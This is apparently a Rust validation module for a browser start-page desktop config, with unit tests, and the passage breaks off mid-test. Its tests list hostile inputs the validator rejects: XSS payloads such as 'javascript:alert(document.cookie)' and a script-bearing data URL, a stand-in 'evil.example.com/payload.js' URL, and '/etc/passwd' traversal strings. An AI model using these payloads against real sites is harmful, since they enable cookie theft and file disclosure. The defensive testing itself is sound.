use chrono::NaiveDate;

use crate::models::dto::{DesktopConfig, DesktopItem};

use super::{
    css::validate_safe_custom_css_with_origins,
    url::{
        is_safe_http_or_https_url, validate_json_value_depth, validate_optional_css_color,
        validate_safe_font_url, validate_safe_icon_value, validate_safe_link_or_font_url,
        validate_safe_wallpaper_value, validate_unit_ratio,
    },
};

pub const MAX_DESKTOP_PAGES: usize = 50;
pub const MAX_ITEMS_PER_CONTAINER: usize = 5_000;
pub const MAX_TOTAL_DESKTOP_ITEMS: usize = 10_000;
pub const MAX_DOCK_ITEMS: usize = 200;
pub const MAX_SEARCH_ENGINES: usize = 200;
pub const MAX_SEARCH_HISTORY_ITEMS: usize = 500;
pub const MAX_FAVORITE_WALLPAPERS: usize = 1_000;
pub const MAX_TODOS: usize = 2_000;
pub const MAX_NOTES: usize = 1_000;
pub const MAX_POMODORO_HISTORY_DAYS: usize = 5_000;
pub const MAX_EXTENSION_PROFILES: usize = 20;
pub const MAX_EXTENSION_PROFILE_IDS: usize = 200;
pub const MAX_CLOCK_ZONES: usize = 8;
pub const MAX_DESKTOP_ITEM_DESCRIPTION_CHARS: usize = 160;
pub const MAX_SEARCH_ENGINE_BANG_CHARS: usize = 12;
pub const MAX_JSON_VALUE_DEPTH: usize = 16;
const MAX_FOLDER_NESTING_DEPTH: usize = 8;

/// Validate strict `YYYY-MM-DD` calendar date string.
pub fn validate_iso_date_ymd(raw: &str, field_label: &str) -> Result<(), String> {
    let trimmed = raw.trim();
    if trimmed.is_empty() {
        return Ok(());
    }
    let bytes = trimmed.as_bytes();
    if bytes.len() != 10
        || bytes[4] != b'-'
        || bytes[7] != b'-'
        || !bytes[0..4].iter().all(|b| b.is_ascii_digit())
        || !bytes[5..7].iter().all(|b| b.is_ascii_digit())
        || !bytes[8..10].iter().all(|b| b.is_ascii_digit())
        || NaiveDate::parse_from_str(trimmed, "%Y-%m-%d").is_err()
    {
        return Err(format!(
            "{field_label} 格式无效，请使用 YYYY-MM-DD 日期格式"
        ));
    }
    Ok(())
}

fn validate_desktop_item_tree(
    item: &DesktopItem,
    depth: usize,
    total_items: &mut usize,
) -> Result<(), String> {
    *total_items = total_items.saturating_add(1);
    if *total_items > MAX_TOTAL_DESKTOP_ITEMS {
        return Err(format!(
            "桌面图标与组件总数量不能超过 {} 个",
            MAX_TOTAL_DESKTOP_ITEMS
        ));
    }
    if depth > MAX_FOLDER_NESTING_DEPTH {
        return Err("桌面文件夹嵌套层级过深".to_string());
    }
    if item.id.trim().is_empty() || item.id.chars().count() > 128 {
        return Err("桌面项目 ID 长度必须在 1~128 个字符之间".to_string());
    }
    if item.name.chars().count() > 256 {
        return Err("桌面项目名称长度不能超过 256 个字符".to_string());
    }
    if !matches!(
        item.item_type.as_str(),
        "link" | "folder" | "widget" | "system" | "tool"
    ) {
        return Err(format!(
            "不支持的桌面项目类型: {}",
            item.item_type.chars().take(32).collect::<String>()
        ));
    }
    if !matches!(item.size.as_str(), "1x1" | "2x1" | "1x2" | "2x2" | "4x2") {
        return Err(format!(
            "不支持的桌面项目尺寸: {}",
            item.size.chars().take(16).collect::<String>()
        ));
    }
    if let Some(ref wt) = item.widget_type {
        let wt_trimmed = wt.trim();
        if !wt_trimmed.is_empty()
            && !matches!(
                wt_trimmed,
                "weather"
                    | "todo"
                    | "notes"
                    | "pomodoro"
                    | "translate"
                    | "clock"
                    | "countdown"
                    | "hotlist"
                    | "quotes"
            )
        {
            return Err(format!(
                "不支持的小组件类型: {}",
                wt_trimmed.chars().take(32).collect::<String>()
            ));
        }
    }
    if let Some(ref icon_text) = item.icon_text {
        if icon_text.chars().count() > 32 {
            return Err("桌面图标文字长度不能超过 32 个字符".to_string());
        }
    }
    if let Some(ref desc) = item.description {
        if desc.chars().count() > MAX_DESKTOP_ITEM_DESCRIPTION_CHARS {
            return Err(format!(
                "桌面项目描述长度不能超过 {} 个字符",
                MAX_DESKTOP_ITEM_DESCRIPTION_CHARS
            ));
        }
    }
    if let Some(ref url) = item.url {
        validate_safe_link_or_font_url(url, "桌面图标链接")?;
    }
    if let Some(ref icon) = item.icon {
        validate_safe_icon_value(icon, "桌面图标资源")?;
    }
    if let Some(ref bg_color) = item.bg_color {
        validate_optional_css_color(bg_color, "桌面图标背景色")?;
    }
    if let Some(ref cfg_val) = item.config {
        validate_json_value_depth(cfg_val, MAX_JSON_VALUE_DEPTH, "桌面组件 config")?;
        if let Some(cfg_obj) = cfg_val.as_object() {
            if let Some(rss_url) = cfg_obj.get("rssUrl").and_then(|v| v.as_str()) {
                let trimmed = rss_url.trim();
                if !trimmed.is_empty() && !is_safe_http_or_https_url(trimmed) {
                    return Err("RSS 订阅地址仅支持合法的 http:// 或 https:// 链接".to_string());
                }
            }
            if let Some(rss_title) = cfg_obj.get("rssTitle").and_then(|v| v.as_str()) {
                if rss_title.chars().count() > 120 {
                    return Err("RSS 订阅标题长度不能超过 120 个字符".to_string());
                }
            }
            if item.widget_type.as_deref() == Some("weather") {
                if let Some(city_alias) = cfg_obj.get("cityAlias").and_then(|v| v.as_str()) {
                    if city_alias.chars().count() > 64 {
                        return Err("天气卡片自定义显示别名长度不能超过 64 个字符".to_string());
                    }
                }
                if let Some(lat) = cfg_obj.get("lat").and_then(|v| v.as_f64()) {
                    if !lat.is_finite() || !(-90.0..=90.0).contains(&lat) {
                        return Err("天气卡片纬度必须在 -90 到 90 之间".to_string());
                    }
                }
                if let Some(lon) = cfg_obj.get("lon").and_then(|v| v.as_f64()) {
                    if !lon.is_finite() || !(-180.0..=180.0).contains(&lon) {
                        return Err("天气卡片经度必须在 -180 到 180 之间".to_string());
                    }
                }
                if let Some(ext_url) = cfg_obj.get("externalUrl").and_then(|v| v.as_str()) {
                    let trimmed = ext_url.trim();
                    if !trimmed.is_empty() {
                        if trimmed.len() > 1024 {
                            return Err("天气自定义外链长度不能超过 1024 个字符".to_string());
                        }
                        let probe = trimmed
                            .replace("{city}", "Shanghai")
                            .replace("{lat}", "31.23")
                            .replace("{lon}", "121.47");
                        if !is_safe_http_or_https_url(&probe) {
                            return Err(
                                "天气自定义外链仅支持合法的 http:// 或 https:// 链接".to_string()
                            );
                        }
                    }
                }
            }
        }
    }
    if let Some(ref shell_val) = item.shell {
        validate_json_value_depth(shell_val, MAX_JSON_VALUE_DEPTH, "桌面组件 shell")?;
        if let Some(shell_obj) = shell_val.as_object() {
            if let Some(op) = shell_obj.get("opacity").and_then(|v| v.as_f64()) {
                validate_unit_ratio(op, "桌面组件 shell.opacity")?;
            }
            if let Some(tint) = shell_obj.get("bgTint").and_then(|v| v.as_str()) {
                validate_optional_css_color(tint, "桌面组件 shell.bgTint")?;
            }
        }
    }
    if let Some(ref pos) = item.free_pos {
        if !matches!(pos.anchor.as_str(), "tl" | "tc" | "tr" | "bl" | "bc" | "br") {
            return Err("桌面自由布局锚点仅支持 tl、tc、tr、bl、bc 或 br".to_string());
        }
        if !pos.x.is_finite()
            || !pos.y.is_finite()
            || !(-10_000.0..=10_000.0).contains(&pos.x)
            || !(-10_000.0..=10_000.0).contains(&pos.y)
        {
            return Err("桌面自由布局坐标偏移超出有效范围".to_string());
        }
    }
    if let Some(ref children) = item.children {
        if children.len() > MAX_ITEMS_PER_CONTAINER {
            return Err(format!(
                "单个文件夹内项目数量不能超过 {} 个",
                MAX_ITEMS_PER_CONTAINER
            ));
        }
        for child in children {
            validate_desktop_item_tree(child, depth + 1, total_items)?;
        }
    }
    Ok(())
}

/// Validate incoming `DesktopConfig` fields while remaining 100% forward/backward compatible.
pub fn validate_desktop_config(config: &DesktopConfig) -> Result<(), String> {
    validate_desktop_config_with_origins(config, &[])
}

pub fn validate_desktop_config_with_origins(
    config: &DesktopConfig,
    allowed_origins: &[String],
) -> Result<(), String> {
    if config.pages.len() > MAX_DESKTOP_PAGES {
        return Err(format!("桌面分页数量不能超过 {} 页", MAX_DESKTOP_PAGES));
    }
    if config.dock.len() > MAX_DOCK_ITEMS {
        return Err(format!("Dock 栏项目数量不能超过 {} 个", MAX_DOCK_ITEMS));
    }
    if config.search_engines.len() > MAX_SEARCH_ENGINES {
        return Err(format!(
            "搜索引擎列表数量不能超过 {} 个",
            MAX_SEARCH_ENGINES
        ));
    }
    if config.search_history.len() > MAX_SEARCH_HISTORY_ITEMS {
        return Err(format!(
            "搜索历史记录条数不能超过 {} 条",
            MAX_SEARCH_HISTORY_ITEMS
        ));
    }
    if config.favorite_wallpapers.len() > MAX_FAVORITE_WALLPAPERS {
        return Err(format!(
            "收藏壁纸数量不能超过 {} 张",
            MAX_FAVORITE_WALLPAPERS
        ));
    }
    if config.widget_data.todos.len() > MAX_TODOS {
        return Err(format!("待办事项数量不能超过 {} 条", MAX_TODOS));
    }
    if config.widget_data.notes.len() > MAX_NOTES {
        return Err(format!("便签数量不能超过 {} 条", MAX_NOTES));
    }
    if let Some(ref history) = config.widget_data.pomodoro.daily_history {
        if history.len() > MAX_POMODORO_HISTORY_DAYS {
            return Err(format!(
                "番茄钟历史统计记录不能超过 {} 条",
                MAX_POMODORO_HISTORY_DAYS
            ));
        }
    }
    if let Some(ref bound_todo_id) = config.widget_data.pomodoro.bound_todo_id {
        if bound_todo_id.chars().count() > 128 {
            return Err("番茄钟绑定待办 ID 长度不能超过 128 个字符".to_string());
        }
    }
    if let Some(ref profiles) = config.widget_data.extension_profiles {
        if profiles.len() > MAX_EXTENSION_PROFILES {
            return Err(format!(
                "扩展场景预设数量不能超过 {} 个",
                MAX_EXTENSION_PROFILES
            ));
        }
        for profile in profiles {
            if profile.id.trim().is_empty() || profile.id.chars().count() > 128 {
                return Err("扩展场景预设 ID 长度必须在 1~128 个字符之间".to_string());
            }
            if profile.name.trim().is_empty() || profile.name.chars().count() > 64 {
                return Err("扩展场景预设名称长度必须在 1~64 个字符之间".to_string());
            }
            if profile.enabled_ids.len() > MAX_EXTENSION_PROFILE_IDS
                || profile.disabled_ids.len() > MAX_EXTENSION_PROFILE_IDS
            {
                return Err(format!(
                    "单个扩展场景预设中的扩展 ID 数量不能超过 {} 个",
                    MAX_EXTENSION_PROFILE_IDS
                ));
            }
            for ext_id in profile
                .enabled_ids
                .iter()
                .chain(profile.disabled_ids.iter())
            {
                if ext_id.trim().is_empty() || ext_id.chars().count() > 128 {
                    return Err("扩展场景预设中的扩展 ID 长度必须在 1~128 个字符之间".to_string());
                }
            }
        }
    }
    if let Some(ref extra) = config.extra {
        validate_json_value_depth(extra, MAX_JSON_VALUE_DEPTH, "扩展字段 extra")?;
    }

    let layout_mode = config.settings.layout.mode.trim();
    if !layout_mode.is_empty() && !matches!(layout_mode, "widget" | "minimal") {
        return Err("布局模式仅支持 widget 或 minimal".to_string());
    }

    let theme = config.settings.layout.theme.trim();
    if !theme.is_empty() && !matches!(theme, "light" | "dark" | "auto" | "sunset") {
        return Err("主题模式仅支持 light、dark、auto 或 sunset".to_string());
    }

    validate_unit_ratio(config.settings.search_bar.opacity, "搜索栏透明度")?;
    validate_unit_ratio(config.settings.dock.opacity, "Dock 栏透明度")?;
    validate_unit_ratio(config.settings.icon.opacity, "图标透明度")?;
    validate_unit_ratio(config.settings.wallpaper.mask_opacity, "壁纸遮罩浓度")?;

    validate_optional_css_color(&config.settings.icon.name_color, "图标文字颜色")?;
    validate_optional_css_color(&config.settings.clock.color, "时钟文字颜色")?;

    if let Some(ref color) = config.settings.color {
        if let Some(ref bg) = color.folder_bg_color {
            validate_optional_css_color(bg, "文件夹背景颜色")?;
        }
        if let Some(opacity) = color.folder_bg_opacity {
            validate_unit_ratio(opacity, "文件夹背景透明度")?;
        }
        if let Some(ref text_color) = color.text_color {
            validate_optional_css_color(text_color, "全局文字颜色")?;
        }
        if let Some(scale) = color.text_scale {
            if !(50..=200).contains(&scale) {
                return Err("全局文字缩放比例必须在 50% 到 200% 之间".to_string());
            }
        }
        if let Some(ref folder_text_color) = color.folder_text_color {
            validate_optional_css_color(folder_text_color, "文件夹文字颜色")?;
        }
        if let Some(size) = color.folder_text_size {
            if !(8..=36).contains(&size) {
                return Err("文件夹文字大小必须在 8px 到 36px 之间".to_string());
            }
        }
        if let Some(ref search_text_color) = color.search_text_color {
            validate_optional_css_color(search_text_color, "搜索栏文字颜色")?;
        }
        if let Some(ref ui_text_color) = color.ui_text_color {
            validate_optional_css_color(ui_text_color, "界面文字颜色")?;
        }
    }

    if let Some(ref coords) = config.widget_data.weather_coords {
        if !coords.lat.is_finite()
            || !coords.lon.is_finite()
            || !(-90.0..=90.0).contains(&coords.lat)
            || !(-180.0..=180.0).contains(&coords.lon)
        {
            return Err("天气组件经纬度坐标超出有效范围".to_string());
        }
    }

    if let Some(ref css) = config.settings.layout.custom_css {
        validate_safe_custom_css_with_origins(css, allowed_origins)?;
    }

    if let Some(ref font_family) = config.settings.layout.custom_font_family {
        if font_family.chars().count() > 256 {
            return Err("自定义字体名称长度不能超过 256 个字符".to_string());
        }
    }

    if let Some(ref font_url) = config.settings.layout.custom_font_url {
        if font_url.len() > 2048 {
            return Err("自定义字体链接长度不能超过 2048 个字符".to_string());
        }
        validate_safe_font_url(font_url, "自定义字体链接")?;
    }

    if !config.settings.wallpaper.value.trim().is_empty() {
        validate_safe_wallpaper_value(&config.settings.wallpaper.value, None, "桌面壁纸地址")?;
    }
    if let Some(ref thumb) = config.settings.wallpaper.thumbnail {
        if !thumb.trim().is_empty() {
            validate_safe_wallpaper_value(thumb, None, "桌面壁纸缩略图")?;
        }
    }

    for fav in &config.favorite_wallpapers {
        if !fav.trim().is_empty() {
            validate_safe_wallpaper_value(fav, None, "收藏壁纸地址")?;
        }
    }

    let mut total_items = 0usize;
    for page in &config.pages {
        if page.id.trim().is_empty() || page.id.chars().count() > 128 {
            return Err("桌面分页 ID 长度必须在 1~128 个字符之间".to_string());
        }
        if page.name.chars().count() > 128 {
            return Err("桌面分页名称长度不能超过 128 个字符".to_string());
        }
        if let Some(ref page_mode) = page.layout_mode {
            let trimmed_mode = page_mode.trim();
            if !trimmed_mode.is_empty() && !matches!(trimmed_mode, "grid" | "free") {
                return Err("桌面分页布局模式仅支持 grid 或 free".to_string());
            }
        }
        if page.items.len() > MAX_ITEMS_PER_CONTAINER {
            return Err(format!(
                "单页桌面项目数量不能超过 {} 个",
                MAX_ITEMS_PER_CONTAINER
            ));
        }
        for item in &page.items {
            validate_desktop_item_tree(item, 0, &mut total_items)?;
        }
    }

    for dock_item in &config.dock {
        if dock_item.id.trim().is_empty() || dock_item.id.chars().count() > 128 {
            return Err("Dock 项目 ID 长度必须在 1~128 个字符之间".to_string());
        }
        if dock_item.name.chars().count() > 256 {
            return Err("Dock 项目名称长度不能超过 256 个字符".to_string());
        }
        if !matches!(dock_item.item_type.as_str(), "link" | "system" | "tool") {
            return Err(format!(
                "不支持的 Dock 项目类型: {}",
                dock_item.item_type.chars().take(32).collect::<String>()
            ));
        }
        if let Some(ref icon_text) = dock_item.icon_text {
            if icon_text.chars().count() > 32 {
                return Err("Dock 图标文字长度不能超过 32 个字符".to_string());
            }
        }
        if let Some(ref url) = dock_item.url {
            validate_safe_link_or_font_url(url, "Dock 图标链接")?;
        }
        if let Some(ref icon) = dock_item.icon {
            validate_safe_icon_value(icon, "Dock 图标资源")?;
        }
        if let Some(ref bg_color) = dock_item.bg_color {
            validate_optional_css_color(bg_color, "Dock 图标背景色")?;
        }
    }

    for todo in &config.widget_data.todos {
        if todo.text.chars().count() > 2000 {
            return Err("单条待办内容长度不能超过 2000 个字符".to_string());
        }
        if let Some(ref due_date) = todo.due_date {
            validate_iso_date_ymd(due_date, "待办截止日期")?;
        }
    }

    for note in &config.widget_data.notes {
        if note.title.chars().count() > 256 {
            return Err("便签标题长度不能超过 256 个字符".to_string());
        }
        if note.content.chars().count() > 50_000 {
            return Err("单条便签内容长度不能超过 50000 个字符".to_string());
        }
        if let Some(ref color) = note.color {
            validate_optional_css_color(color, "便签背景色")?;
        }
    }

    for query in &config.search_history {
        if query.chars().count() > 512 {
            return Err("单条搜索历史长度不能超过 512 个字符".to_string());
        }
    }

    for engine in &config.search_engines {
        if engine.id.trim().is_empty() || engine.id.chars().count() > 64 {
            return Err("搜索引擎 ID 长度必须在 1~64 个字符之间".to_string());
        }
        if engine.name.chars().count() > 128 {
            return Err("搜索引擎名称长度不能超过 128 个字符".to_string());
        }
        if !engine.url.trim().is_empty() {
            validate_safe_link_or_font_url(&engine.url, "搜索引擎链接")?;
        }
        if let Some(ref icon) = engine.icon {
            validate_safe_icon_value(icon, "搜索引擎图标")?;
        }
        if let Some(ref bang) = engine.bang {
            let trimmed = bang.trim();
            if !trimmed.is_empty()
                && (trimmed.len() > MAX_SEARCH_ENGINE_BANG_CHARS
                    || !trimmed.bytes().all(|b| b.is_ascii_alphanumeric()))
            {
                return Err(format!(
                    "搜索引擎快捷前缀仅支持 1~{} 位英文字母或数字",
                    MAX_SEARCH_ENGINE_BANG_CHARS
                ));
            }
        }
    }

    if let Some(ref locale) = config.settings.layout.locale {
        if locale.chars().count() > 16 {
            return Err("界面语言代码长度不能超过 16 个字符".to_string());
        }
    }

    if let Some(ref potato) = config.settings.layout.potato_mode {
        let p = potato.trim();
        if !p.is_empty() && !matches!(p, "auto" | "on" | "off") {
            return Err("低配性能模式仅支持 auto、on 或 off".to_string());
        }
    }

    if let Some(ref greeting_name) = config.settings.clock.greeting_name {
        if greeting_name.chars().count() > 64 {
            return Err("问候语昵称长度不能超过 64 个字符".to_string());
        }
    }

    if let Some(ref provider) = config.settings.clock.weather_external_provider {
        if !matches!(
            provider.as_str(),
            "bing" | "baidu" | "cma" | "windy" | "msn" | "accuweather" | "custom"
        ) {
            return Err("时钟外部天气网站类型无效".to_string());
        }
    }

    if let Some(ref ext_url) = config.settings.clock.weather_external_url {
        let trimmed = ext_url.trim();
        if !trimmed.is_empty() {
            if trimmed.len() > 1024 {
                return Err("时钟天气自定义外链长度不能超过 1024 个字符".to_string());
            }
            let probe = trimmed
                .replace("{city}", "Shanghai")
                .replace("{lat}", "31.23")
                .replace("{lon}", "121.47");
            if !is_safe_http_or_https_url(&probe) {
                return Err("时钟天气自定义外链仅支持合法的 http:// 或 https:// 链接".to_string());
            }
        }
    }

    if let Some(ref zones) = config.settings.clock.zones {
        if zones.len() > MAX_CLOCK_ZONES {
            return Err(format!("多时区时钟数量不能超过 {} 个", MAX_CLOCK_ZONES));
        }
        for zone in zones {
            let id_trimmed = zone.id.trim();
            if id_trimmed.is_empty() || id_trimmed.chars().count() > 64 {
                return Err("时区条目 ID 长度必须在 1~64 个字符之间".to_string());
            }
            let tz_trimmed = zone.timezone.trim();
            if tz_trimmed.is_empty()
                || tz_trimmed.len() > 64
                || !tz_trimmed
                    .bytes()
                    .all(|b| b.is_ascii_alphanumeric() || matches!(b, b'/' | b'_' | b'-' | b'+'))
            {
                return Err("时区标识符格式无效，请使用合法的 IANA 时区或 local".to_string());
            }
            if let Some(ref label) = zone.label {
                if label.chars().count() > 40 {
                    return Err("时区自定义名称长度不能超过 40 个字符".to_string());
                }
            }
            if let Some(ref weather_city) = zone.weather_city {
                if weather_city.chars().count() > 64 {
                    return Err("时区天气城市名称长度不能超过 64 个字符".to_string());
                }
            }
            if let Some(ref coords) = zone.weather_coords {
                if !coords.lat.is_finite()
                    || !coords.lon.is_finite()
                    || !(-90.0..=90.0).contains(&coords.lat)
                    || !(-180.0..=180.0).contains(&coords.lon)
                {
                    return Err("时区天气经纬度坐标超出有效范围".to_string());
                }
            }
        }
    }

    Ok(())
}

#[cfg(test)]
mod tests {
    use serde_json::{json, Value};

    use crate::models::{
        default_desktop_config_from_presets, load_presets_file, validate_safe_wallpaper_value,
        DesktopConfig, NoteItem, MAX_CUSTOM_CSS_CHARS, MAX_DESKTOP_PAGES,
    };

    #[test]
    fn legacy_desktop_config_deserializes_cleanly_without_new_optional_fields() {
        let legacy_json = json!({
            "pages": [{
                "id": "page-1",
                "name": "主页",
                "items": [{
                    "id": "w-weather",
                    "type": "widget",
                    "name": "天气",
                    "size": "2x2",
                    "widgetType": "weather"
                }]
            }],
            "dock": [],
            "searchEngines": [],
            "activeEngineId": "baidu",
            "searchHistory": ["rust"],
            "settings": {
                "openMode": { "iconOpenInNewTab": true, "searchOpenInNewTab": true },
                "searchBar": {
                    "visible": true, "height": 46, "borderRadius": 23, "opacity": 0.85,
                    "showHistory": true, "showSuggestions": true, "enableTranslate": true,
                    "autoClearInput": false, "placeholder": "搜索..."
                },
                "dock": {
                    "visible": true, "autoHide": false, "iconSize": 48, "opacity": 0.72,
                    "showDivider": true, "showLabels": true
                },
                "icon": {
                    "size": 64, "borderRadius": 16, "opacity": 1.0, "gapX": 24, "gapY": 22,
                    "showName": true, "nameFontSize": 12, "nameColor": "#ffffff", "maxWidth": 1200
                },
                "clock": {
                    "visible": true, "format24h": true, "showSeconds": false, "showDate": true,
                    "showWeekday": true, "showLunar": true, "fontSize": 56, "fontWeight": 500,
                    "color": "#ffffff"
                },
                "wallpaper": {
                    "type": "solid", "value": "#1e293b", "blur": 0, "maskOpacity": 0.15,
                    "autoRotateBing": false
                },
                "layout": {
                    "mode": "widget", "theme": "auto", "scrollSwitchPage": true, "showPageIndicator": true
                }
            },
            "favoriteWallpapers": [],
            "widgetData": {
                "todos": [],
                "notes": [{
                    "id": "n1", "title": "旧便签", "content": "内容", "updatedAt": "2026-12-01T00:00:00Z"
                }],
                "weatherCity": "北京",
                "pomodoro": {
                    "focusMinutes": 25, "shortBreakMinutes": 5, "longBreakMinutes": 15, "completedCount": 3
                }
            }
        });

        let parsed: DesktopConfig =
            serde_json::from_value(legacy_json).expect("legacy DesktopConfig must deserialize");
        assert!(parsed.validate().is_ok());
        assert!(parsed.extra.is_none());
        assert!(parsed.pages[0].pinned.is_none());
        assert!(parsed.pages[0].items[0].config.is_none());
        assert!(parsed.pages[0].items[0].shell.is_none());
        assert!(parsed.widget_data.notes[0].theme.is_none());
        assert!(parsed.widget_data.pomodoro.daily_history.is_none());

        // Re-serializing legacy config omits None optional fields cleanly
        let reserialized: Value = serde_json::to_value(&parsed).unwrap();
        assert!(reserialized.get("extra").is_none());
        assert!(reserialized["pages"][0].get("pinned").is_none());
        assert!(reserialized["pages"][0]["items"][0].get("config").is_none());
    }

    #[test]
    fn extended_desktop_config_roundtrips_sunset_theme_new_widgets_and_validates_css_limit() {
        let extended_json = json!({
            "pages": [{
                "id": "page-pinned",
                "name": "置顶工作台",
                "pinned": true,
                "items": [
                    {
                        "id": "w-countdown",
                        "type": "widget",
                        "name": "发版倒数日",
                        "size": "2x1",
                        "widgetType": "countdown",
                        "config": { "targetDate": "2026-12-31", "lunar": false },
                        "shell": { "opacity": 0.9, "borderRadius": 20, "glass": true, "frameless": false }
                    },
                    {
                        "id": "w-hot",
                        "type": "widget",
                        "name": "全网热榜",
                        "size": "2x2",
                        "widgetType": "hotlist",
                        "config": { "sources": ["github", "hackernews", "v2ex"] }
                    },
                    {
                        "id": "w-quotes",
                        "type": "widget",
                        "name": "每日一言",
                        "size": "2x1",
                        "widgetType": "quotes",
                        "shell": { "frameless": true }
                    }
                ]
            }],
            "settings": {
                "searchBar": {
                    "visible": true, "height": 46, "borderRadius": 23, "opacity": 0.85,
                    "showHistory": true, "showSuggestions": true, "enableTranslate": true,
                    "autoClearInput": false, "placeholder": "搜索...",
                    "preferredTranslateEngine": "deepl",
                    "localSearchFirst": true
                },
                "clock": {
                    "visible": true, "format24h": true, "showSeconds": false, "showDate": true,
                    "showWeekday": true, "showLunar": true, "fontSize": 56, "fontWeight": 500,
                    "color": "#ffffff",
                    "showGreeting": true,
                    "greetingName": "Wood",
                    "showNaturalWeather": true
                },
                "layout": {
                    "mode": "widget",
                    "theme": "sunset",
                    "scrollSwitchPage": true,
                    "showPageIndicator": true,
                    "showAdvancedSettings": true,
                    "freeSnapToGrid": false,
                    "potatoMode": "auto",
                    "customFontFamily": "LXGW WenKai",
                    "customFontUrl": "https://cdn.example.com/lxgw.woff2",
                    "customCss": ".clock-title { letter-spacing: 0.04em; }"
                }
            },
            "widgetData": {
                "notes": [{
                    "id": "n1", "title": "灵感", "content": "架构解耦", "theme": "emerald",
                    "updatedAt": "2026-12-08T00:00:00Z"
                }],
                "pomodoro": {
                    "focusMinutes": 25, "shortBreakMinutes": 5, "longBreakMinutes": 15,
                    "completedCount": 8,
                    "dailyHistory": { "2026-12-07": 3, "2026-12-08": 5.0 }
                }
            },
            "extra": { "schemaRev": 2, "customPluginState": { "enabled": true } }
        });

        let mut cfg: DesktopConfig =
            serde_json::from_value(extended_json).expect("extended DesktopConfig must deserialize");
        assert!(cfg.validate().is_ok());

        let roundtrip: Value = serde_json::to_value(&cfg).unwrap();
        assert_eq!(roundtrip["pages"][0]["pinned"], json!(true));
        assert_eq!(roundtrip["pages"][0]["items"][0]["widgetType"], "countdown");
        assert_eq!(
            roundtrip["pages"][0]["items"][0]["config"]["targetDate"],
            "2026-12-31"
        );
        assert_eq!(
            roundtrip["pages"][0]["items"][0]["shell"]["borderRadius"],
            20
        );
        assert_eq!(roundtrip["pages"][0]["items"][1]["widgetType"], "hotlist");
        assert_eq!(roundtrip["pages"][0]["items"][2]["widgetType"], "quotes");
        assert_eq!(
            roundtrip["settings"]["searchBar"]["preferredTranslateEngine"],
            "deepl"
        );
        assert_eq!(roundtrip["settings"]["searchBar"]["localSearchFirst"], true);
        assert_eq!(roundtrip["settings"]["clock"]["showGreeting"], true);
        assert_eq!(roundtrip["settings"]["clock"]["greetingName"], "Wood");
        assert_eq!(roundtrip["settings"]["clock"]["showNaturalWeather"], true);
        assert_eq!(roundtrip["settings"]["layout"]["theme"], "sunset");
        assert_eq!(
            roundtrip["settings"]["layout"]["showAdvancedSettings"],
            true
        );
        assert_eq!(roundtrip["settings"]["layout"]["freeSnapToGrid"], false);
        assert_eq!(roundtrip["settings"]["layout"]["potatoMode"], "auto");
        assert_eq!(
            roundtrip["settings"]["layout"]["customFontFamily"],
            "LXGW WenKai"
        );
        assert_eq!(roundtrip["widgetData"]["notes"][0]["theme"], "emerald");
        assert_eq!(
            roundtrip["widgetData"]["pomodoro"]["dailyHistory"]["2026-12-08"],
            5
        );
        assert_eq!(roundtrip["extra"]["schemaRev"], 2);

        // Oversized custom_css (> 65536 chars) fails validation
        cfg.settings.layout.custom_css = Some("a".repeat(MAX_CUSTOM_CSS_CHARS + 1));
        assert!(cfg.validate().is_err());

        // Invalid theme mode fails validation
        cfg.settings.layout.custom_css = None;
        cfg.settings.layout.theme = "unknown-theme".to_string();
        assert!(cfg.validate().is_err());
    }

    #[test]
    fn dto_url_scheme_validation_blocks_xss_schemes_and_preserves_presets_compatibility() {
        let presets =
            load_presets_file("../docs/presets.json").expect("docs/presets.json should parse");
        let mut cfg = default_desktop_config_from_presets(&presets);
        assert!(
            cfg.validate().is_ok(),
            "default desktop config from presets.json must pass URL validation"
        );
        for wp in presets
            .solid_wallpapers
            .iter()
            .chain(presets.curated_wallpapers.iter())
        {
            assert!(
                validate_safe_wallpaper_value(&wp.url, Some(&wp.wallpaper_type), "preset wp")
                    .is_ok(),
                "preset wallpaper {} ({}) must pass validation",
                wp.id,
                wp.url
            );
        }

        // Safe relative /uploads/, idb://, and raster data:image/png are permitted where appropriate
        cfg.settings.layout.custom_font_url = Some("/uploads/font.woff2".to_string());
        cfg.settings.wallpaper.value =
            "data:image/png;base64,iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mNk+M9QDwADhgGAWjR9awAAAABJRU5ErkJggg=="
                .to_string();
        cfg.favorite_wallpapers = vec![
            "idb://wp-abcdef123456".to_string(),
            "linear-gradient(135deg, #0f2027 0%, #203a43 50%, #2c5364 100%)".to_string(),
            "#1e293b".to_string(),
        ];
        assert!(cfg.validate().is_ok());

        // Reject dangerous schemes across custom_font_url, DesktopItem.url, folder children, DockItem.url, and wallpaper
        for bad_url in [
            "javascript:alert(1)",
            "JAVASCRIPT:alert(document.cookie)",
            "vbscript:msgbox(1)",
            "data:text/html,<script>alert(1)</script>",
            "data:image/svg+xml;base64,PHN2ZyBvbmxvYWQ9YWxlcnQoMSk+PC9zdmc+",
            "//evil.example.com/payload.js",
            "/uploads/../etc/passwd",
            "/uploads/%2e%2e/etc/passwd",
        ] {
            let mut bad_font = cfg.clone();
            bad_font.settings.layout.custom_font_url = Some(bad_url.to_string());
            assert!(
                bad_font.validate().is_err(),
                "custom_font_url should reject {bad_url}"
            );

            let mut bad_item = cfg.clone();
            bad_item.pages[0].items[0].url = Some(bad_url.to_string());
            assert!(
                bad_item.validate().is_err(),
                "DesktopItem.url should reject {bad_url}"
            );

            let mut bad_dock = cfg.clone();
            bad_dock.dock[0].url = Some(bad_url.to_string());
            assert!(
                bad_dock.validate().is_err(),
                "DockItem.url should reject {bad_url}"
            );

            assert!(
                validate_safe_wallpaper_value(bad_url, Some("image"), "wallpaper").is_err(),
                "wallpaper validator should reject {bad_url}"
            );
            assert!(
                validate_safe_wallpaper_value(bad_url, Some("gradient"), "wallpaper").is_err(),
                "gradient wallpaper validator should reject {bad_url}"
            );
        }

        // custom_font_url MUST align with BASELINE_CSP (`font-src 'self' data: https:;`):
        // reject plaintext `http://` while accepting `https://` and `/uploads/`.
        let mut http_font = cfg.clone();
        http_font.settings.layout.custom_font_url =
            Some("http://cdn.example.com/font.woff2".to_string());
        assert!(http_font.validate().is_err());
        let mut https_font = cfg.clone();
        https_font.settings.layout.custom_font_url =
            Some("https://cdn.example.com/font.woff2".to_string());
        assert!(https_font.validate().is_ok());

        // Production same-origin `blob:https://...` allowed when origin is in `allowed_origins`,
        // while third-party `blob:https://evil.example.com/...` remains rejected.
        let mut prod_blob_cfg = cfg.clone();
        prod_blob_cfg.settings.layout.custom_css = Some(
